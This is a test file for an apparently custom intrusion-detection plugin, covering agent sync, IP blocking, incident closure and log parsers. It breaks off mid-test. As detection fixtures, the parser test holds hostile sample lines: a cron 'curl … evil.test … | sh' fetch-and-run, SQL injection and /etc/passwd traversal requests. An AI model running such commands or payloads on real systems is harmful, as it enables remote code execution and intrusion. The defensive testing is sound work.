import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import test from 'node:test';
import { register } from '../plugins/sirena/server.mjs';

const noop = () => {};
const marked = (kind, data) =>
  `---DEMENTIA_SIRENA_${kind}---\n${JSON.stringify(data)}\n---END_DEMENTIA_SIRENA_${kind}---`;
const status = { running: true, auditd_mode: 'fallback', agent_version: '1.1.4', firewall_backend: 'none' };

function fixture(t, beforeRegister = noop) {
  const db = new DatabaseSync(':memory:');
  t.after(() => db.close());
  db.exec(`
    CREATE TABLE servers(id INTEGER, name TEXT, host TEXT, status TEXT, remote_panel_id INTEGER);
    INSERT INTO servers VALUES (1,'local','localhost','online',NULL);
  `);
  const handlers = {};
  const router = {};
  for (const method of ['get', 'post', 'put', 'patch', 'delete']) {
    router[method] = (path, fn) => { handlers[method + path] = fn; };
  }
  let settings, teardown;
  const calls = [], intervals = [], notifications = [];
  const ssh = {
    runExclusive: (_, fn) => fn(), getCredentials: s => s, sudo: () => '', shellQuote: v => `'${String(v).replace(/'/g, `'\\''`)}'`,
    executeCommand(server, cmd, { input }) {
      if (!input) return { code: 0, stdout: '192.0.2.1' };
      const [script, encoded] = input.split('@@DEMENTIA_SIRENA_PAYLOAD@@');
      const payload = encoded && JSON.parse(Buffer.from(encoded, 'base64'));
      calls.push({ server, cmd, script, payload, encoded });
      if (/SIRENA_MODE='?block'?/.test(cmd)) {
        if (ssh.blockReply !== undefined) return { code: 0, stdout: ssh.blockReply };
        const ips = (cmd.match(/SIRENA_TARGET_IP='([^']*)'/)?.[1] || '').split(' ').filter(Boolean);
        return { code: 0, stdout: ips.map(ip => `BLOCKED:iptables:${ip}`).join('\n') };
      }
      if (/SIRENA_MODE='?fail2ban-status'?/.test(cmd)) {
        return { code: 0, stdout: ssh.fail2ban ?? marked('FAIL2BAN', { installed: false, running: false, version: '', config: {}, jails: [] }) };
      }
      return { code: 0, stdout: ssh.reply ?? marked('STATUS', status) };
    },
  };
  beforeRegister(db);
  const start = () => register({
    db, ssh, router, asyncHandler: fn => fn, transaction: fn => fn(), parseId: Number,
    HttpError: class extends Error { constructor(code, message) { super(message); this.status = code; } },
    getSetting: () => settings, setSetting: (_, value) => { settings = value; },
    registerNodeBadges: noop, registerNodeTeardown: fn => { teardown = fn; }, registerUninstallBlocker: noop, scheduleInterval: fn => intervals.push(fn),
    telegram: { notify: async text => { notifications.push(text); return true; } },
    migration: { isBackgroundPaused: () => !!ssh.paused },
  });
  start();
  async function request(op, body = {}) {
    const handler = handlers[op === 'settings' ? 'put/settings' : `post/nodes/:id/${op}`];
    let result;
    await handler({ params: { id: '1' }, body, user: { username: 'operator', role: 'admin' } }, { json: value => { result = value; } });
    return result;
  }
  async function api(method, path, body = {}, user = { username: 'operator', role: 'admin' }) {
    const handler = handlers[method + path];
    assert.ok(handler, `no handler for ${method}${path}`);
    let result;
    await handler({ params: {}, query: method === 'get' ? body : {}, body, user }, { json: value => { result = value; } });
    return result;
  }
  return { db, ssh, calls, request, api, intervals, notifications, teardown, start, node: () => db.prepare('SELECT * FROM plg_sirena_nodes WHERE server_id=1').get() };
}

function insertAlert(db, ip, overrides = {}) {
  const ts = '2026-01-01T00:00:00.000Z';
  const info = db.prepare(`
    INSERT INTO plg_sirena_alerts (server_id, rule_id, fingerprint, severity, status, title, src_ip, first_seen_at, last_seen_at, updated_at)
    VALUES (?, 'ssh_bruteforce', ?, 'high', ?, ?, ?, ?, ?, ?)
  `).run(overrides.server_id ?? 1, `fp:${ip}`, overrides.status || 'open', overrides.title || `Перебор с ${ip}`, ip,
    overrides.first_seen_at || ts, ts, overrides.updated_at || ts);
  return Number(info.lastInsertRowid);
}

async function runSteps(api, token, first = {}) {
  let step;
  let initial = true;
  do {
    step = await api('post', '/response/ssh-step', { token, ...(initial ? first : {}) });
    initial = false;
  } while (step.remaining > 0);
  return step;
}

test('Обновление сохраняет курсор, удаление и новая установка начинают журнал заново', async t => {
  const { db, request, node, ssh } = fixture(t);
  await request('install');
  db.exec('UPDATE plg_sirena_nodes SET last_cursor=427');
  await request('install');
  assert.equal(node().last_cursor, 427);
  await request('remove');
  assert.equal(node().last_cursor, 0);
  db.exec('UPDATE plg_sirena_nodes SET last_cursor=427'); // запись от старой версии
  await request('install');
  assert.equal(node().last_cursor, 0);
  ssh.reply = marked('PULL', { ...status, cursor: 1, events: [{ id: 1 }] });
  assert.equal((await request('sync')).pulled, 1);
  assert.equal(node().last_cursor, 1);
});

test('Повреждённый ответ не подтверждает установку или синхронизацию', async t => {
  const { request, node, ssh, db } = fixture(t);
  ssh.reply = '';
  await assert.rejects(request('install'), { status: 502 });
  assert.equal(node(), undefined);
  ssh.reply = marked('STATUS', status);
  await request('install');
  db.exec("UPDATE plg_sirena_nodes SET last_sync_at='previous', last_cursor=12");
  for (const reply of ['', marked('PULL', {}), marked('PULL', { ...status, events: [], cursor: 13 }),
    marked('PULL', { ...status, events: [null], cursor: 12 })]) {
    ssh.reply = reply;
    await assert.rejects(request('sync'), { status: 502 });
    assert.equal(node().last_sync_at, 'previous');
    assert.equal(node().last_cursor, 12);
    assert.equal(node().status, 'error');
    assert.ok(node().last_error);
  }
  ssh.reply = marked('PULL', { ...status, running: false, events: [], cursor: 12 });
  await request('sync');
  assert.equal(node().status, 'stopped');
  assert.equal(node().last_error, null);
});

test('Конфигурация сохраняет модули, пропускает партнёров и сообщает об ошибках', async t => {
  const { request, calls, ssh, db } = fixture(t);
  await request('install', { modules: { docker: false } });
  db.exec(`
    INSERT INTO servers VALUES(2,'partner','','',9);
    INSERT INTO plg_sirena_nodes(server_id, installed) VALUES(2,1);
  `);
  const changes = { port_scan_threshold: 42, ssh_bruteforce_threshold: 12,
    ignore_panel_ssh: false, allowlist_ips: ['192.0.2.2'] };
  assert.deepEqual((await request('settings', changes)).failed_nodes, []);
  assert.equal(calls.length, 2);
  const { script, encoded, payload, cmd } = calls.at(-1);
  assert.match(cmd, /SIRENA_MODE='?configure'?/);
  assert.equal(payload.config.modules.docker, false);
  assert.deepEqual(payload.config, { ...changes, modules: calls[0].payload.config.modules });
  execFileSync('bash', ['-n'], { input: script });
  // Run only the configuration/status fragment with a fake service and a temporary config.
  const fragment = script.slice(script.indexOf('print_status()'), script.indexOf('if [ "$MODE" = "install" ]'));
  const output = execFileSync('bash', ['-se'], { encoding: 'utf8', env: { PATH: process.env.PATH, SIRENA_PAYLOAD_B64: encoded },
    input: `MODE=configure
CONFIG_FILE=$(mktemp)
trap 'rm -f "$CONFIG_FILE"' EXIT
echo '{}' > "$CONFIG_FILE"
EVENTS_FILE=/dev/null
STATUS_START=---DEMENTIA_SIRENA_STATUS---
STATUS_END=---END_DEMENTIA_SIRENA_STATUS---
systemctl() { if [ "$1" = restart ]; then cat "$CONFIG_FILE"; echo; fi; }
read_meta() { echo "$2"; }
detect_fw_backend() { echo none; }
${fragment}` });
  const [config, reply] = output.split('---DEMENTIA_SIRENA_STATUS---');
  assert.deepEqual(JSON.parse(config), payload.config);
  assert.equal(JSON.parse(reply.split('---END_DEMENTIA_SIRENA_STATUS---')[0]).running, true);
  ssh.reply = '';
  assert.deepEqual((await request('settings', changes)).failed_nodes, ['local']);
});

test('Агент восстанавливает ID из обоих журналов после аварийного завершения', async t => {
  const { request, calls } = fixture(t);
  await request('install');
  execFileSync('python3', ['-c', `
import sys, tempfile
from pathlib import Path
ns = {'__name__': 'test'}
exec(sys.stdin.read(), ns)
with tempfile.TemporaryDirectory() as tmp:
    for name in ('STATE_PATH', 'EVENTS_PATH', 'EVENTS_ROTATED'):
        ns[name] = str(Path(tmp) / name)
    Writer = ns['EventWriter']
    writer = Writer()
    for i in range(12):
        writer.emit({'title': 'test'})
    events = Path(ns['EVENTS_PATH'])
    with events.open('ab') as f:
        f.write(b'{"id":')
    Writer().emit({})
    assert ns['json'].loads(events.read_text().splitlines()[-1])['id'] == 13
    events.rename(ns['EVENTS_ROTATED'])
    Writer().emit({})
    assert ns['json'].loads(events.read_text())['id'] == 14
`], { input: calls[0].payload.agent });
});

test('Массовое реагирование блокирует IP с подтверждением и закрывает инциденты', async t => {
  const { db, api } = fixture(t);
  db.exec('INSERT INTO plg_sirena_nodes(server_id, installed) VALUES(1,1)');
  const a1 = insertAlert(db, '45.148.10.20');
  const a2 = insertAlert(db, '91.204.15.22');
  db.exec(`INSERT INTO plg_sirena_blocks(server_id, ip, expires_at, created_at, active) VALUES(1, '91.204.15.22', NULL, '2026-01-01', 1)`);

  const preview = await api('post', '/response/ssh-preview', { all_open: true });
  assert.equal(preview.alerts, 2);
  assert.equal(preview.ips, 2);
  assert.equal(preview.total, 2);
  assert.equal(preview.existing, 1);
  assert.deepEqual(preview.skipped, []);

  const done = await runSteps(api, preview.token, { duration_min: 1440, resolve: true, resolve_existing: true });
  assert.equal(done.blocked, 1);
  assert.equal(done.existing, 1);
  assert.equal(done.resolved, 2);
  assert.deepEqual(done.review, []);

  const closed = db.prepare("SELECT COUNT(*) c FROM plg_sirena_alerts WHERE status = 'resolved'").get().c;
  assert.equal(closed, 2);
  // Постоянная блокировка не укорачивается до 24 часов
  assert.equal(db.prepare("SELECT expires_at FROM plg_sirena_blocks WHERE ip = '91.204.15.22'").get().expires_at, null);
  const temp = db.prepare("SELECT expires_at, backend FROM plg_sirena_blocks WHERE ip = '45.148.10.20'").get();
  assert.ok(Date.parse(temp.expires_at) > Date.now() + 23 * 3600 * 1000);
  assert.equal(temp.backend, 'iptables');
  // В истории инцидента зафиксировано реагирование
  const history = db.prepare('SELECT * FROM plg_sirena_responses WHERE alert_id = ?').all(a1);
  assert.equal(history.length, 1);
  assert.equal(history[0].actor, 'operator');
  assert.match(history[0].action, /закрыт/);
  assert.ok(db.prepare('SELECT 1 FROM plg_sirena_responses WHERE alert_id = ?').get(a2));
});

test('Инцидент с успешным входом SSH остаётся на ручной проверке', async t => {
  const { db, api } = fixture(t);
  db.exec('INSERT INTO plg_sirena_nodes(server_id, installed) VALUES(1,1)');
  insertAlert(db, '45.148.10.20');
  const compromised = insertAlert(db, '91.204.15.22');
  db.prepare(`INSERT INTO plg_sirena_events (server_id, ts, category, event_type, severity, title, src_ip)
    VALUES (1, '2026-01-01T00:05:00.000Z', 'ssh', 'ssh_login', 'medium', 'Вход', '91.204.15.22')`).run();

  const preview = await api('post', '/response/ssh-preview', { all_open: true });
  assert.equal(preview.skipped.length, 1);
  assert.match(preview.skipped[0].reason, /успешный вход/);
  assert.equal(preview.total, 1);

  const done = await runSteps(api, preview.token, { duration_min: 1440 });
  assert.equal(done.resolved, 1);
  assert.equal(done.review.length, 1);
  assert.equal(done.review[0].id, compromised);
  assert.equal(db.prepare('SELECT status FROM plg_sirena_alerts WHERE id = ?').get(compromised).status, 'open');
  assert.equal(db.prepare("SELECT active FROM plg_sirena_blocks WHERE ip = '91.204.15.22'").get(), undefined);
});

test('Без подтверждения ноды инцидент не закрывается, повтор достаёт только ошибки', async t => {
  const { db, api, ssh } = fixture(t);
  db.exec('INSERT INTO plg_sirena_nodes(server_id, installed) VALUES(1,1)');
  insertAlert(db, '45.148.10.20');
  insertAlert(db, '91.204.15.22');

  ssh.blockReply = '';
  const preview = await api('post', '/response/ssh-preview', { all_open: true });
  const failed = await runSteps(api, preview.token, { duration_min: 1440 });
  assert.equal(failed.failed, 2);
  assert.equal(failed.resolved, 0);
  assert.equal(failed.errors.length, 2);
  assert.equal(db.prepare("SELECT COUNT(*) c FROM plg_sirena_alerts WHERE status = 'open'").get().c, 2);
  assert.equal(db.prepare('SELECT COUNT(*) c FROM plg_sirena_blocks').get().c, 0);

  delete ssh.blockReply;
  const step = await api('post', '/response/ssh-step', { token: preview.token, retry: true });
  assert.equal(step.remaining, 0);
  assert.equal(step.blocked, 2);
  assert.equal(step.resolved, 2);
  assert.equal(db.prepare("SELECT COUNT(*) c FROM plg_sirena_alerts WHERE status = 'resolved'").get().c, 2);
});

test('IP из белого списка не блокируется, инцидент остаётся открытым', async t => {
  const { db, api, request } = fixture(t);
  db.exec('INSERT INTO plg_sirena_nodes(server_id, installed) VALUES(1,1)');
  insertAlert(db, '45.148.10.20');
  await request('settings', { allowlist_ips: ['45.148.10.20'] });

  const preview = await api('post', '/response/ssh-preview', { all_open: true });
  assert.equal(preview.total, 0);
  assert.equal(preview.skipped.length, 1);
  const done = await runSteps(api, preview.token, { duration_min: 1440 });
  assert.equal(done.resolved, 0);
  assert.equal(done.review.length, 1);
  assert.equal(db.prepare('SELECT COUNT(*) c FROM plg_sirena_blocks').get().c, 0);
});

test('Закрытие по выбору оператора и массовое закрытие выбранных без реагирования', async t => {
  const { db, api } = fixture(t);
  db.exec('INSERT INTO plg_sirena_nodes(server_id, installed) VALUES(1,1)');
  insertAlert(db, '45.148.10.20');
  const a2 = insertAlert(db, '91.204.15.22');

  const preview = await api('post', '/response/ssh-preview', { ids: [a2] });
  assert.equal(preview.alerts, 1);
  const done = await runSteps(api, preview.token, { duration_min: 0, resolve: false });
  assert.equal(done.blocked, 1);
  assert.equal(done.resolved, 0);
  assert.equal(db.prepare('SELECT status FROM plg_sirena_alerts WHERE id = ?').get(a2).status, 'open');
  assert.equal(db.prepare("SELECT expires_at FROM plg_sirena_blocks WHERE ip = '91.204.15.22'").get().expires_at, null);

  const res = await api('post', '/alerts/bulk-status', { ids: [a2], status: 'resolved' });
  assert.equal(res.updated, 1);
  assert.equal(db.prepare('SELECT status FROM plg_sirena_alerts WHERE id = ?').get(a2).status, 'resolved');
});

test('Клиент: сводка, предпросмотр, пошаговое выполнение и итоговый отчёт', async () => {
  const listeners = { c: {}, d: {} };
  const addL = (scope) => (type, fn) => { (listeners[scope][type] ||= []).push(fn); };
  const container = { innerHTML: '', addEventListener: addL('c'), removeEventListener: () => {}, querySelector: () => null, contains: () => true };
  globalThis.document = { addEventListener: addL('d'), removeEventListener: () => {} };
  globalThis.HTMLElement = class {};

  const sshAlerts = [
    { id: 1, server_id: 1, server_name: 'DE-1', rule_id: 'ssh_bruteforce', severity: 'high', status: 'open',
      title: 'Перебор SSH с 45.1.1.1', src_ip: '45.1.1.1', first_seen_at: '2026-01-01', last_seen_at: '2026-01-01', event_count: 42,
      responses: [{ actor: 'op', action: 'Блокировка подтверждена. Инцидент закрыт.', created_at: '2026-01-01' }] },
    { id: 2, server_id: 1, server_name: 'DE-1', rule_id: 'ssh_bruteforce', severity: 'high', status: 'open',
      title: 'Перебор SSH с 46.2.2.2', src_ip: '46.2.2.2', first_seen_at: '2026-01-01', last_seen_at: '2026-01-01', event_count: 9, responses: [] },
  ];
  let stepCalls = 0;
  const api = async (path) => {
    if (path.includes('/alerts?')) {
      return { alerts: sshAlerts, total: 2, counts: { open: 2, ack: 0, resolved: 0 }, ssh_summary: { alerts: 2, ips: 2, nodes: 1 } };
    }
    if (path.endsWith('/blocks?active_only=1')) return { blocks: [] };
    if (path.endsWith('/response/ssh-preview')) {
      return { token: 'tok', alerts: 2, ips: 2, nodes: 1, total: 2, existing: 0,
        skipped: [{ id: 9, ip: '1.1.1.1', reason: 'успешный вход' }], ids: [1, 2] };
    }
    if (path.endsWith('/response/ssh-step')) {
      stepCalls++;
      if (stepCalls === 1) return { remaining: 1, total: 2, blocked: 1, existing: 0, failed: 0, resolved: 0, errors: [] };
      return { remaining: 0, total: 2, blocked: 2, existing: 0, failed: 0, resolved: 2, review: [], errors: [] };
    }
    return {};
  };
  const ctx = { pluginId: 'sirena', section: 'alerts', readOnly: false, apiFetch: api, toast: () => {}, confirm: async () => true };
  const { mount } = await import('../plugins/sirena/client.mjs');
  const dispose = mount(container, ctx);
  await new Promise(r => setTimeout(r, 60));

  const fireClick = async (attrs) => {
    const el = {
      dataset: attrs,
      hasAttribute: (a) => Object.keys(attrs).some(k => 'data-' + k.replace(/[A-Z]/g, c => '-' + c.toLowerCase()) === a),
    };
    for (const fn of listeners.c.click || []) await fn({ target: { closest: () => el } });
  };

  try {
    assert.match(container.innerHTML, /data-respond-all-ssh/);
    assert.match(container.innerHTML, /data-alert-respond/);
    assert.equal((container.innerHTML.match(/data-alert-select/g) || []).length, 2);
    assert.match(container.innerHTML, /Блокировка подтверждена/);

    await fireClick({ respondAllSsh: '' });
    await new Promise(r => setTimeout(r, 60));
    assert.match(container.innerHTML, /Реагировать и закрыть/);
    assert.match(container.innerHTML, /ручную проверку/);
    assert.match(container.innerHTML, /data-mr-duration="1440" class="[^"]*bg-brand/);
    assert.match(container.innerHTML, /Только на затронутых нодах/);

    await fireClick({ mrSubmit: '' });
    await new Promise(r => setTimeout(r, 250));
    assert.match(container.innerHTML, /Реагирование завершено/);
    assert.match(container.innerHTML, /Инцидентов закрыто/);
    assert.equal(stepCalls, 2);
  } finally {
    dispose();
  }
});

test('Клиент: автообновление событий сохраняет текст, фокус и позицию курсора в фильтре', async () => {
  const listeners = { c: {}, d: {} };
  const addL = (scope) => (type, fn) => { (listeners[scope][type] ||= []).push(fn); };
  const originalDocument = globalThis.document;
  const originalHTMLElement = globalThis.HTMLElement;
  const originalSetInterval = globalThis.setInterval;
  const originalClearInterval = globalThis.clearInterval;
  const intervals = [];

  class FakeInput {
    constructor(owner, key, generation) {
      this.owner = owner;
      this.dataset = { f: key };
      this.generation = generation;
      this.tagName = 'INPUT';
      this.value = '';
      this.selectionStart = 0;
      this.selectionEnd = 0;
    }
    hasAttribute(name) { return name === 'data-f'; }
    focus() { document.activeElement = this; }
    setSelectionRange(start, end) { this.selectionStart = start; this.selectionEnd = end; }
  }

  const container = {
    _innerHTML: '',
    generation: 0,
    nodes: new Map(),
    addEventListener: addL('c'),
    removeEventListener: () => {},
    querySelectorAll: () => [],
    get innerHTML() { return this._innerHTML; },
    set innerHTML(html) {
      this._innerHTML = String(html);
      this.generation += 1;
      this.nodes.clear();
      if (document.activeElement?.owner === this) document.activeElement = null;
    },
    querySelector(selector) {
      const match = String(selector).match(/^\[data-f="([^"]+)"\]$/);
      if (!match) return null;
      const key = match[1];
      if (!this.nodes.has(key)) {
        const input = new FakeInput(this, key, this.generation);
        const valueMatch = this._innerHTML.match(new RegExp(`<input data-f="${key}" value="([^"]*)"`));
        if (valueMatch) input.value = valueMatch[1];
        this.nodes.set(key, input);
      }
      return this.nodes.get(key);
    },
    contains(el) {
      return el?.owner === this && el.generation === this.generation;
    },
  };

  globalThis.document = { activeElement: null, addEventListener: addL('d'), removeEventListener: () => {} };
  globalThis.HTMLElement = class {};
  globalThis.setInterval = (fn, ms) => {
    intervals.push({ fn, ms });
    return intervals.length;
  };
  globalThis.clearInterval = () => {};

  const api = async (path) => {
    if (path.includes('/events?')) return { events: [], total: 0 };
    if (path.endsWith('/nodes')) return { nodes: [] };
    if (path.endsWith('/blocks?active_only=1')) return { blocks: [] };
    return {};
  };

  const { mount } = await import('../plugins/sirena/client.mjs');
  const dispose = mount(container, { pluginId: 'sirena', section: 'events', readOnly: false, apiFetch: api, toast: () => {} });

  try {
    await new Promise((resolve) => setTimeout(resolve, 50));
    const input = container.querySelector('[data-f="q"]');
    assert.ok(input);
    input.focus();
    input.value = 'partial command';
    input.setSelectionRange(7, 7);

    assert.equal(intervals.length, 1);
    intervals[0].fn();
    await new Promise((resolve) => setTimeout(resolve, 50));

    const active = document.activeElement;
    assert.equal(active, container.querySelector('[data-f="q"]'));
    assert.equal(active?.value, 'partial command');
    assert.equal(active?.selectionStart, 7);
    assert.equal(active?.selectionEnd, 7);
  } finally {
    dispose();
    if (originalDocument === undefined) delete globalThis.document;
    else globalThis.document = originalDocument;
    if (originalHTMLElement === undefined) delete globalThis.HTMLElement;
    else globalThis.HTMLElement = originalHTMLElement;
    globalThis.setInterval = originalSetInterval;
    globalThis.clearInterval = originalClearInterval;
  }
});

test('Парсеры агента: VPN/прокси, Docker-сервисы, Web/WAF/БД/FTP и системные PAM/cron/OOM/ClamAV/firewall', () => {
  const src = fs.readFileSync(new URL('../plugins/sirena/server.mjs', import.meta.url), 'utf8');
  const match = src.match(/const AGENT_SCRIPT = String\.raw`([\s\S]*?)`;/);
  assert.ok(match, 'AGENT_SCRIPT not found');

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sirena-parsers-'));
  const agentFile = path.join(tmpDir, 'agent.py');
  fs.writeFileSync(agentFile, match[1], 'utf8');

  const pyTest = `
import importlib.util, json, sys
spec = importlib.util.spec_from_file_location("sirena_agent", sys.argv[1])
mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mod)

events = []
class FakeWriter:
    def emit(self, ev):
        events.append(ev)

cfg = mod.load_config()
w = FakeWriter()

# 1. Web / WAF / Traefik / HAProxy / Nginx error / PHP-FPM
web = mod.WebWordPressCollector(w, cfg)
web._parse_log_line('ModSecurity: Access denied with code 403 (phase 2). [client 203.0.113.10] [id "942100"] [msg "SQL Injection Attack Detected"] [uri "/login"]')
web._parse_log_line(json.dumps({"ClientHost": "203.0.113.11", "RequestMethod": "GET", "RequestPath": "/index.php?id=1%20union%20select%201", "DownstreamStatus": 200, "request_User-Agent": "curl/8.0"}))
web._parse_log_line('Dec 13 12:00:00 haproxy[123]: 203.0.113.12:51234 [13/Dec/2026:12:00:00.000] https~ backend/srv 0/0/1/2/3 200 1234 - - ---- 1/1/0/0/0 0/0 "GET /../../etc/passwd HTTP/1.1"')
for _ in range(3):
    web._parse_log_line('2026/12/13 12:00:00 [error] 1#1: *1 limiting requests, excess: 5.120 by zone "api", client: 203.0.113.13, server: example.com')
    web._parse_log_line('2026/12/13 12:00:00 [error] 1#1: *2 user "admin": password mismatch, client: 203.0.113.14, server: example.com')
    web._parse_log_line('[13-Dec-2026 12:00:00] WARNING: [pool www] child 42 exited on signal 11 (SIGSEGV) after 10.0 seconds from start (php-fpm)')
for k in list(web._agg.keys()):
    web._agg[k]["t"] = 0
with web._agg_lock:
    ready = [web._agg.pop(k) for k in list(web._agg.keys())]
for item in ready:
    if item["count"] >= item["threshold"]:
        w.emit({"category": item["category"], "event_type": item["event_type"], "src_ip": item["ip"], "count": item["count"]})

# 2. Services: MongoDB, ClickHouse, FTP
svc = mod.ServiceAuthCollector(w, cfg)
for _ in range(3):
    svc._parse_service_line("mongod", json.dumps({"msg": "Authentication failed", "attr": {"remote": "203.0.113.20:44444", "principalName": "root"}}))
    svc._parse_service_line("clickhouse-server", "2026.12.13 12:00:00 [ 1 ] <Error> Access: Authentication failed: password is incorrect for user 'default' from 203.0.113.21")
for _ in range(5):
    svc._parse_service_line("vsftpd", 'Sun Dec 13 12:00:00 2026 [pid 10] [admin] FAIL LOGIN: Client "203.0.113.22"')
with svc._agg_lock:
    ready = [svc._agg.pop(k) for k in list(svc._agg.keys())]
for item in ready:
    if item["count"] >= item["threshold"]:
        w.emit({"category": item["category"], "event_type": item["event_type"], "src_ip": item["ip"], "process_name": item["proc"], "count": item["count"]})

# 3. VPN & Proxy (Xray/VLESS, AmneziaWG, Caddy TLS)
vpn = mod.VpnProxyCollector(w, cfg, web_collector=web)
for _ in range(5):
    vpn._parse_vpn_line("dementia-vless xray", "2026/12/13 12:00:00 from 203.0.113.30:55555 rejected REALITY invalid request")
    vpn._parse_vpn_line("amnezia-awg", "Invalid handshake initiation from 203.0.113.31:51820")
for _ in range(3):
    vpn._parse_vpn_line("dementia-vless xray", "2026/12/13 12:00:00 from 203.0.113.32:55555 invalid user")
    vpn._parse_vpn_line("dementia-caddy", "tls.obtain acme: error obtaining certificate for example.com")
vpn._flush_buckets(force=True)

# 4. Docker Services (Stalwart, AdGuard, RustDesk, Midnight)
dsvc = mod.DockerServiceLogsCollector(w, cfg, service_collector=svc)
for _ in range(5):
    dsvc._parse_container_line("stalwart-mail", "SMTP authentication failed remote_ip=203.0.113.40 account=admin@example.com")
    dsvc._parse_container_line("rustdesk-hbbs", "invalid key from 203.0.113.42:21116")
    dsvc._parse_container_line("midnight-protocol", "POST /api/login 401 unauthorized client=203.0.113.43")
for _ in range(3):
    dsvc._parse_container_line("adguard-home", "POST /control/login 401 wrong password from 203.0.113.41")
dsvc._flush_buckets(force=True)

# 5. System: PAM, Cron, Kernel OOM, Kernel module, ClamAV, Firewall burst
ssh = mod.SshAuthCollector(w, cfg)
ssh._parse_line("login", "pam_unix(login:auth): authentication failure; logname= uid=0 euid=0 tty=tty1 ruser= rhost=203.0.113.50 user=root")
ssh._parse_line("CRON", "(root) CMD (curl -fsSL http://evil.test/x.sh | sh)")
ssh._parse_line("crontab", "(root) REPLACE (root)")

net = mod.NetworkCollector(w, cfg)
fw_buckets = {}
net._parse_kernel_line("Out of memory: Killed process 4242 (xray) total-vm:512000kB", fw_buckets)
net._parse_kernel_line("myrootkit: loading out-of-tree module taints kernel.", fw_buckets)
for _ in range(30):
    net._parse_kernel_line("[UFW BLOCK] IN=eth0 OUT= SRC=203.0.113.51 DST=10.0.0.1 PROTO=TCP SPT=50000 DPT=443", fw_buckets)

sysd = mod.SystemdCollector(w, cfg)
sysd._parse_clamav_line("/tmp/dropper.bin: Eicar-Signature FOUND")

print(json.dumps(events))
`;

  try {
    const out = execFileSync('python3', ['-c', pyTest, agentFile], { encoding: 'utf8' });
    const emitted = JSON.parse(out);
    const has = (cat, type, extra) => emitted.some((e) =>
      e.category === cat && e.event_type === type && (!extra || Object.entries(extra).every(([k, v]) => e[k] === v))
    );

    assert.ok(has('waf', 'waf_blocked', { src_ip: '203.0.113.10' }), 'ModSecurity WAF');
    assert.ok(has('web', 'web_sqli', { src_ip: '203.0.113.11' }), 'Traefik JSON SQLi');
    assert.ok(has('web', 'web_traversal', { src_ip: '203.0.113.12' }), 'HAProxy Path Traversal');
    assert.ok(has('web', 'web_rate_limited', { src_ip: '203.0.113.13' }), 'Nginx rate-limit');
    assert.ok(has('web', 'web_auth_failed', { src_ip: '203.0.113.14' }), 'Nginx Basic Auth');
    assert.ok(has('web', 'web_upstream_crash'), 'PHP-FPM crash');

    assert.ok(has('database', 'db_auth_failed', { src_ip: '203.0.113.20', process_name: 'mongodb' }), 'MongoDB auth');
    assert.ok(has('database', 'db_auth_failed', { src_ip: '203.0.113.21', process_name: 'clickhouse' }), 'ClickHouse auth');
    assert.ok(has('ftp', 'ftp_auth_failed', { src_ip: '203.0.113.22', process_name: 'vsftpd' }), 'vsftpd auth');

    assert.ok(has('vpn', 'xray_reality_probe', { src_ip: '203.0.113.30' }), 'Xray Reality probe');
    assert.ok(has('vpn', 'vpn_handshake_invalid', { src_ip: '203.0.113.31' }), 'AmneziaWG invalid handshake');
    assert.ok(has('vpn', 'xray_auth_failed', { src_ip: '203.0.113.32' }), 'Xray auth failed');
    assert.ok(has('vpn', 'proxy_tls_error'), 'Caddy TLS/ACME error');

    assert.ok(has('mail', 'mail_auth_failed', { src_ip: '203.0.113.40' }), 'Stalwart Docker auth');
    assert.ok(has('dns', 'dns_admin_auth_failed', { src_ip: '203.0.113.41' }), 'AdGuard Docker auth');
    assert.ok(has('vpn', 'rustdesk_auth_failed', { src_ip: '203.0.113.42' }), 'RustDesk Docker auth');
    assert.ok(has('web', 'midnight_auth_failed', { src_ip: '203.0.113.43' }), 'Midnight Docker auth');

    assert.ok(has('auth', 'pam_auth_failed', { src_ip: '203.0.113.50' }), 'PAM auth failed');
    assert.ok(has('exec', 'cron_suspicious'), 'Cron suspicious command');
    assert.ok(has('auth', 'cron_tamper'), 'Crontab tamper');
    assert.ok(has('kernel', 'kernel_oom_kill', { process_name: 'xray' }), 'Kernel OOM kill');
    assert.ok(has('kernel', 'kernel_module_load'), 'Kernel module load');
    assert.ok(has('firewall', 'firewall_drop_burst', { src_ip: '203.0.113.51' }), 'Firewall drop burst');
    assert.ok(has('malware', 'clamav_malware_found', { file_path: '/tmp/dropper.bin' }), 'ClamAV malware found');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Корреляция и модули: новые категории (vpn, dns, ftp, waf, malware, kernel) создают инциденты', async (t) => {
  const f = fixture(t);
  const pulled = [
    { id: 1, ts: new Date().toISOString(), category: 'vpn', event_type: 'xray_reality_probe', severity: 'high', title: 'Зондирование Xray', summary: 'IP: 198.51.100.10', src_ip: '198.51.100.10', process_name: 'xray', count: 6 },
    { id: 2, ts: new Date().toISOString(), category: 'waf', event_type: 'waf_blocked', severity: 'high', title: 'ModSecurity WAF', summary: 'SQLi', src_ip: '198.51.100.11', process_name: 'modsecurity', count: 1 },
    { id: 3, ts: new Date().toISOString(), category: 'ftp', event_type: 'ftp_auth_failed', severity: 'high', title: 'Перебор FTP', summary: 'vsftpd', src_ip: '198.51.100.12', process_name: 'vsftpd', count: 5 },
    { id: 4, ts: new Date().toISOString(), category: 'dns', event_type: 'dns_admin_auth_failed', severity: 'high', title: 'Перебор AdGuard', summary: '401', src_ip: '198.51.100.13', process_name: 'adguard', count: 3 },
    { id: 5, ts: new Date().toISOString(), category: 'malware', event_type: 'clamav_malware_found', severity: 'critical', title: 'ClamAV threat', summary: '/tmp/x', file_path: '/tmp/x', process_name: 'clamav', count: 1 },
    { id: 6, ts: new Date().toISOString(), category: 'kernel', event_type: 'kernel_oom_kill', severity: 'high', title: 'OOM Killer', summary: 'killed xray', process_name: 'xray', count: 1 },
  ];

  f.ssh.reply = marked('STATUS', { ...status, agent_version: '1.2.0' });
  await f.request('install', { modules: { vpn: true, docker_logs: true } });

  f.ssh.reply = marked('PULL', { ...status, agent_version: '1.2.0', events: pulled, cursor: 6 });
  const pullRes = await f.request('sync');
  assert.equal(pullRes.pulled, 6);
  assert.equal(pullRes.alerts_created, 6);

  const alerts = await f.api('get', '/alerts');
  const ruleIds = new Set(alerts.alerts.map((a) => a.rule_id));
